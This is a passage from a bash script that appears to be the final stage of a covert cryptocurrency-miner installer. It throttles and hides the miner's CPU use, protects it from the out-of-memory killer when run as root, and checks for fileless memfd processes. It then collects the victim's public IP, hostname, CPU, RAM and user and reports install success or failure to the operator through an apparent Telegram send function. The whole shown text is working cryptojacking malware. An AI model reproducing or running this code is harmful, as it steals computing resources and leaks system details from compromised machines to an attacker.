    fi
    if [ "$CPU_OK" = false ] && command -v cpulimit >/dev/null 2>&1; then
        nohup cpulimit -p "$MINER_PID" -l "$CPULIMIT_TOTAL" -b >/dev/null 2>&1 &
        disown 2>/dev/null
        CPU_OK=true
    fi
    if [ "$CPU_OK" = false ]; then
        renice 19 -p "$MINER_PID" >/dev/null 2>&1
        command -v ionice >/dev/null 2>&1 && ionice -c 3 -p "$MINER_PID" >/dev/null 2>&1
        if command -v taskset >/dev/null 2>&1; then
            CL=""
            for i in $(seq 0 $(( ALLOWED - 1 ))); do CL="${CL:+$CL,}$i"; done
            taskset -cp "$CL" "$MINER_PID" >/dev/null 2>&1
        fi
    fi
    [ "$IS_ROOT" = true ] && echo -999 > "/proc/$MINER_PID/oom_score_adj" 2>/dev/null
fi

# ============================================
# STEP 10: VERIFY
# ============================================
sleep 2
RUNNING=false
[ -f "$F_PID" ] && kill -0 "$(cat "$F_PID" 2>/dev/null)" 2>/dev/null && RUNNING=true
if [ "$RUNNING" = false ]; then
    command -v ss >/dev/null 2>&1 && ss -tnp 2>/dev/null | grep -qE ":1[0-8][0-9]{3}" && RUNNING=true
fi
if [ "$RUNNING" = false ]; then
    for ep in /proc/[0-9]*/exe; do
        _rp=$(echo "$ep" | grep -o '[0-9]*' | tail -1)
        [ "$(stat -c %u "/proc/$_rp" 2>/dev/null)" = "$(id -u)" ] || continue
        readlink "$ep" 2>/dev/null | grep -q "memfd" && RUNNING=true && break
    done
fi

SYS_IP=$(curl -s4 --max-time 5 ifconfig.me 2>/dev/null || wget -qO- --timeout=5 ifconfig.me 2>/dev/null || echo "unknown")
SYS_CPU=$(grep -m1 'model name' /proc/cpuinfo 2>/dev/null | cut -d: -f2 | xargs || echo "unknown")

build_msg() {
    printf '<b>[Miner %s]</b>\n<b>Host:</b> %s\n<b>IP:</b> %s\n<b>OS:</b> %s\n<b>CPU:</b> %s (%sC/%sT)\n<b>RAM:</b> %sMB (free:%sMB)\n<b>RX:</b> %s | Port:%s\n<b>User:</b> %s (root=%s)\n<b>Tier:</b> %s\n<b>Limit:</b> %s%%' \
        "$1" "$(hostname 2>/dev/null)" "$SYS_IP" "${PRETTY_NAME:-unknown}" \
        "$SYS_CPU" "$CPU_CORES" "$THREADS" "$RAM_MB" "$RAM_FREE" \
        "$RX_MODE" "$MO_PORT" "$(whoami)" "$IS_ROOT" "$LOADER_MODE" "$CPU_LIMIT"
}

if [ "$RUNNING" = true ]; then
    tg_send "$(build_msg 'INSTALLED')"
    echo "OK"
else
    # Retry with longer wait
    bash "$F_STARTUP" >/dev/null 2>&1
    sleep 15
    RUNNING2=false
    [ -f "$F_PID" ] && kill -0 "$(cat "$F_PID" 2>/dev/null)" 2>/dev/null && RUNNING2=true
    [ "$RUNNING2" = false ] && command -v ss >/dev/null 2>&1 && \
        ss -tnp 2>/dev/null | grep -qE ":1[0-8][0-9]{3}" && RUNNING2=true
    [ "$RUNNING2" = false ] && for ep in /proc/[0-9]*/exe; do
        _rp=$(echo "$ep" | grep -o '[0-9]*' | tail -1)
        [ "$(stat -c %u "/proc/$_rp" 2>/dev/null)" = "$(id -u)" ] || continue
        readlink "$ep" 2>/dev/null | grep -q "memfd" && RUNNING2=true && break
    done

    if [ "$RUNNING2" = true ]; then
        tg_send "$(build_msg 'INSTALLED (retry)')"
        echo "OK"
    else
        _dbg_pf="N"
        _dbg_alive="N"
        [ -f "$F_PID" ] && _dbg_pf="Y:$(cat "$F_PID" 2>/dev/null)"
        [ "$_dbg_pf" != "N" ] && kill -0 "$(cat "$F_PID" 2>/dev/null)" 2>/dev/null && _dbg_alive="Y"
        _dbg_pay="$([ -f "$F_PAYLOAD" ] && echo "Y:$(wc -c < "$F_PAYLOAD" 2>/dev/null)B" || echo N)"
        _dbg_ldr="$([ -f "$F_LOADER" ] && echo Y || echo N)"
        tg_send "$(build_msg 'FAILED')
<b>--- Debug ---</b>
<b>PIDfile:</b> $_dbg_pf | <b>Alive:</b> $_dbg_alive
<b>Payload:</b> $_dbg_pay | <b>Loader:</b> $_dbg_ldr
<b>Python3:</b> $(python3 --version 2>&1 | head -1)"
        echo "FAIL"
    fi
fi
